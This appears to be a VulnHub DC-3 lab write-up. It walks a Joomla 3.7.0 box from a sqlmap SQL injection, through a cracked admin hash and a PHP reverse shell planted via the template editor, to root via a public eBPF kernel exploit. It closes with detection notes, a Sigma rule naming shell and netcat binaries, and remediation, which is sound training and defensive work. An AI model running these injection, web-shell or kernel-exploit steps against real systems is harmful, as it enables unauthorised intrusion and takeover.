---
title: "DC-3: Joomla SQLi to Root via eBPF double-fdput"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1595.002, T1595.003, T1190, T1110.002, T1078, T1505.003, T1059.004, T1105, T1068]
tools: [Nmap, Gobuster, JoomScan, sqlmap, netcat, gcc]
tags: [vulnhub, boot2root, joomla, sql-injection, web-shell, kernel-exploit]
---

# DC-3: Joomla SQLi to Root via eBPF double-fdput

## Objective

Fully compromise DC-3 (VulnHub) from my own Kali machine on a VirtualBox host-only network. The box has one flag, needs root, and gives no other hints.

## Environment

- Attacker: Kali Linux, 192.168.56.102 (VirtualBox host-only network)
- Target: DC-3 (VulnHub), 192.168.56.115, mapped to `dc-3` in `/etc/hosts`

## What I did

1. Found the target and ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -sn 192.168.56.0/24
   nmap 192.168.56.115 -A
   ```
   Only TCP port 80 was open: Apache 2.4.18 (Ubuntu), identified by `http-generator` as Joomla.

2. Added `192.168.56.115 dc-3` to `/etc/hosts` and enumerated the site:
   ```
   gobuster dir -u http://dc-3 -w /usr/share/wordlists/dirb/common.txt
   joomscan -u http://dc-3
   ```
   JoomScan reported Joomla **3.7.0**, an admin panel at `/administrator/`, directory listing on several `administrator/*` paths and `images/banners`, and no `robots.txt`. It also said "Target Joomla core is not vulnerable", which was wrong (next step).

3. Joomla 3.7.0 is vulnerable to an SQL injection in the `com_fields` component that needs no login (CVE-2017-8917, EDB-42033), through the `list[fullordering]` parameter. Confirmed it with sqlmap:
   ```
   sqlmap -u "http://192.168.56.115/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" \
     --risk=3 --level=5 --random-agent --dbs -p list[fullordering]
   ```
   sqlmap confirmed an error-based injection (`UPDATEXML`) and a time-based blind one. The back end was MySQL on Ubuntu 16.04 or 16.10. Of the five databases listed, `joomladb` was the target.

4. Used the same injection point to list the columns of the Joomla users table and recover the `admin` account's bcrypt password hash:
   ```
   $2y$10$DpfpYjADpejngxNh9GnmCeyIHCWpL97CVRnGeZsVJwR0kWFlfB1Zu
   ```

5. Looked the hash up in a public hash-cracking service, which returned `snoopy` straight away, so I didn't need to run hashcat or John locally.

6. Logged in to `/administrator` with those credentials. Joomla lets an administrator edit template PHP files in the browser, and anything saved there is written to `templates/<name>/` and served over HTTP. That gives authenticated RCE without any further vulnerability. I copied the pentestmonkey `php-reverse-shell.php` from Kali, set its address and port, and saved it as `reverse-shell.php` through the template editor.

7. Requested the file in the browser at `/templates/protostar/reverse-shell.php`. The first attempt failed with "Connection refused (111)" because of a wrong address in the payload (see Mistakes and corrections). With the address corrected, my listener caught the shell:
   ```
   nc -nvlp 4444
   connect to [192.168.56.102] from (UNKNOWN) [192.168.56.115] 35072
   uid=33(www-data) gid=33(www-data) groups=33(www-data)
   ```

8. Basic enumeration as `www-data`: `/etc/passwd` showed one ordinary user, `dc3` (uid 1000), whose home directory held nothing useful. The kernel was `4.4.0-21-generic`, from the Ubuntu 16.04 release, which is a known candidate for local root exploits.

9. Escalated with the public exploit for the eBPF `bpf(BPF_PROG_LOAD)` double-`fdput()` flaw (CVE-2016-4557, EDB-39772). My first download failed with "Permission denied" because `www-data` couldn't write to that directory, so I worked in `/tmp`:
   ```
   tar -xf exploit.tar
   cd ebpf_mapfd_doubleput_exploit
   ./compile.sh      # pointer-size cast warnings only, not fatal
   ./doubleput
   # woohoo, got pointer reuse
   # we have root privs now...
   # uid=0(root) gid=0(root) groups=0(root),33(www-data)
   ```

10. Confirmed root by reading `/root/the-flag.txt`, which holds the box's own completion message.

## What I found

The chain runs from an SQL injection that needs no login to root, and each later step could have been stopped on its own:

- Joomla 3.7.0's `com_fields` component can be injected without logging in (CVE-2017-8917).
- The admin account had a weak password. The injection only gave me the bcrypt hash; the weak password is what broke the account.
- Joomla's template editor turns any administrator login into authenticated RCE. This is intended behaviour rather than a bug, so access to it has to be controlled.
- The kernel (4.4.0-21) was vulnerable to a public local root exploit.

## How I found it

### Recon and SQL injection

1. `nmap -sn` sweep finding 192.168.56.115

   ![nmap -sn sweep finding 192.168.56.115](images/dc3/01.png)

2. `nmap -A` against the target: only port 80, running Joomla

   ![nmap -A against the target: only port 80, running Joomla](images/dc3/02.png)

3. The `dc-3` entry in `/etc/hosts`

   ![The dc-3 entry in /etc/hosts](images/dc3/03.png)

4. Gobuster directory enumeration

   ![Gobuster directory enumeration](images/dc3/04.png)

5. JoomScan reporting Joomla 3.7.0, directory listing and the admin page

   ![JoomScan reporting Joomla 3.7.0, directory listing and the admin page](images/dc3/05.png)

6. Exploit Database entry for CVE-2017-8917 (EDB-42033)

   ![Exploit Database entry for CVE-2017-8917 (EDB-42033)](images/dc3/06.png)

7. sqlmap command against the `list[fullordering]` parameter

   ![sqlmap command against the list[fullordering] parameter](images/dc3/07.png)

8. sqlmap confirming two injection types and listing five databases

   ![sqlmap confirming two injection types and listing five databases](images/dc3/08.png)

9. The same sqlmap command run again

   ![The same sqlmap command run again](images/dc3/09.png)

10. Second run: the same five databases, resumed from the saved session

    ![Second run: the same five databases, resumed from the saved session](images/dc3/10.png)

### Dumping and cracking credentials

11. sqlmap command to list columns and dump data

    ![sqlmap command to list columns and dump data](images/dc3/11.png)

12. Columns of the users table

    ![Columns of the users table](images/dc3/12.png)

13. The command with the invalid `--password,username` option

    ![The command with the invalid --password,username option](images/dc3/13.png)

14. The `admin` row with its password hash

    ![The admin row with its password hash](images/dc3/14.png)

15. The hash cracked to `snoopy` by a public lookup service

    ![The hash cracked to snoopy by a public lookup service](images/dc3/15.png)

### Authenticated RCE through the template editor

16. DC-3 home page, logged in as `admin`: one flag, one entry point and no clues

    ![DC-3 home page, logged in as admin: one flag, one entry point and no clues](images/dc3/16.png)

17. Joomla control panel

    ![Joomla control panel](images/dc3/17.png)

18. Installed templates: Beez3 and Protostar

    ![Installed templates: Beez3 and Protostar](images/dc3/18.png)

19. File list of the Protostar template

    ![File list of the Protostar template](images/dc3/19.png)

20. New `reverse-shell.php` created in the Beez3 template

    ![New reverse-shell.php created in the Beez3 template](images/dc3/20.png)

21. Finding `php-reverse-shell.php` on Kali

    ![Finding php-reverse-shell.php on Kali](images/dc3/21.png)

22. Payload settings, with `$ip` wrongly set to the target (192.168.56.115)

    ![Payload settings, with $ip wrongly set to the target (192.168.56.115)](images/dc3/22.png)

23. Copying the payload and opening it in nano on Kali

    ![Copying the payload and opening it in nano on Kali](images/dc3/23.png)

24. The payload pasted into the template editor

    ![The payload pasted into the template editor](images/dc3/24.png)

25. First request to the shell: connection refused

    ![First request to the shell: connection refused](images/dc3/25.png)

### Shell, enumeration and root

26. Netcat catching the shell as `www-data`

    ![Netcat catching the shell as www-data](images/dc3/26.png)

27. `/etc/passwd`, with one ordinary user, `dc3`

    ![/etc/passwd, with one ordinary user, dc3](images/dc3/27.png)

28. Contents of `/home/dc3`

    ![Contents of /home/dc3](images/dc3/28.png)

29. Exploit Database entry for CVE-2016-4557 (EDB-39772)

    ![Exploit Database entry for CVE-2016-4557 (EDB-39772)](images/dc3/29.png)

30. First exploit download failing with "Permission denied"

    ![First exploit download failing with "Permission denied"](images/dc3/31.png)

31. Unpacking the exploit archive

    ![Unpacking the exploit archive](images/dc3/30.png)

32. Compiling the exploit

    ![Compiling the exploit](images/dc3/32.png)

33. Running the exploit and confirming uid 0

    ![Running the exploit and confirming uid 0](images/dc3/33.png)

34. Root shell and the flag

    ![Root shell and the flag](images/dc3/34.png)

## Mistakes and corrections

- **Reverse shell pointed at the target itself.** In my first version of the payload, `$ip` was set to `192.168.56.115`, which is DC-3's own address. The shell tried to call back to the target, where nothing was listening, and failed with "Connection refused". The address has to be the attacker's listener, `192.168.56.102`.
- **Invalid sqlmap option.** I typed `--password,username --dump`, which isn't a valid sqlmap option. Naming columns is done with `-C`, for example `-D joomladb -T '#__users' -C username,password --dump`.
- **Trusting one scanner.** JoomScan said the Joomla core wasn't vulnerable, but the version it reported is affected by a public CVE. The version number matters more than the verdict.

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | Nmap host sweep and service scan |
| Reconnaissance | [T1595.002 Active Scanning: Vulnerability Scanning](https://attack.mitre.org/techniques/T1595/002/) | JoomScan against the website |
| Reconnaissance | [T1595.003 Active Scanning: Wordlist Scanning](https://attack.mitre.org/techniques/T1595/003/) | Gobuster directory enumeration with a wordlist |
| Initial Access | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) | SQL injection in Joomla `com_fields` (CVE-2017-8917) |
| Credential Access | [T1110.002 Brute Force: Password Cracking](https://attack.mitre.org/techniques/T1110/002/) | bcrypt hash looked up in a public cracking service |
| Initial Access | [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) | Joomla admin login with the recovered password |
| Persistence | [T1505.003 Server Software Component: Web Shell](https://attack.mitre.org/techniques/T1505/003/) | PHP reverse shell saved through the template editor |
| Execution | [T1059.004 Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Shell as `www-data` |
| Command and Control | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) | Exploit archive downloaded to the target |
| Privilege Escalation | [T1068 Exploitation for Privilege Escalation](https://attack.mitre.org/techniques/T1068/) | eBPF double-`fdput()` kernel exploit (CVE-2016-4557) |

## Detection

This chain leaves a trail at most stages:

- **SQL injection (CVE-2017-8917):** repeated requests to `index.php?option=com_fields&view=fields&layout=modal` with SQL keywords such as `UPDATEXML(`, `SLEEP(` or `SELECT` inside the `list[fullordering]` parameter. These show up in web server access logs. sqlmap's run here also caused 2,966 HTTP 500 errors, which is a signal on its own.
- **Hash cracking:** the target can't log this, because it happens on the attacker's side. The controls are strong passwords and fixing the injection.
- **Web shell through the template editor:** a POST to `/administrator/index.php?option=com_templates&...` followed by a new or changed `.php` file under `templates/` that wasn't part of an extension install or update. File-integrity monitoring on that directory catches it.
- **Reverse shell:** the web server process starting `/bin/sh` or `nc` is rarely legitimate.
- **Kernel exploit:** `gcc` and then an unknown binary running as `www-data`, followed by a process in the same tree with uid 0.

Example Sigma rule for the reverse shell. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Web Server Process Spawning a Shell or Netcat
id: e5fc4599-465b-4582-ba6e-fe2a92dc88dc
status: experimental
description: Detects a web server or PHP worker starting a shell or netcat, consistent with a web shell or injected reverse shell.
tags:
    - attack.persistence
    - attack.t1505.003
    - attack.execution
    - attack.t1059.004
logsource:
    category: process_creation
    product: linux
detection:
    selection:
        ParentImage|endswith:
            - '/apache2'
            - '/httpd'
            - '/nginx'
        Image|endswith:
            - '/sh'
            - '/bash'
            - '/dash'
            - '/nc'
            - '/ncat'
            - '/nc.traditional'
            - '/nc.openbsd'
    selection_php:
        ParentImage|contains: '/php-fpm'
        Image|endswith:
            - '/sh'
            - '/bash'
            - '/dash'
            - '/nc'
            - '/ncat'
            - '/nc.traditional'
            - '/nc.openbsd'
    condition: 1 of selection*
falsepositives:
    - Web applications that run system commands on purpose, for example to convert files
level: high
```

The rule names `dash` and the two netcat variants because `/bin/sh` and `nc` are usually links to them on Debian and Ubuntu, and a process event normally records the real binary.

## Fix/remediation

- Update Joomla. CVE-2017-8917 was fixed in 3.7.1.
- Enforce strong, unique administrator passwords with multi-factor authentication, and check new passwords against a breached-password list.
- Restrict `/administrator` by network or VPN, and make template files read-only for the web server account so that the editor can't write PHP.
- Keep the kernel patched, and don't leave compilers such as `gcc` on production web servers.
- Turn off directory listing in Apache.

## Tools used

Nmap, Gobuster, JoomScan, sqlmap, a public hash-lookup service, the pentestmonkey `php-reverse-shell.php`, netcat, gcc and the public eBPF double-`fdput()` exploit (EDB-39772).

---

[← DC-2](lab-dc2.md) · [All EH practical exam prep labs](README.md) · [DC-4 →](lab-dc4.md)
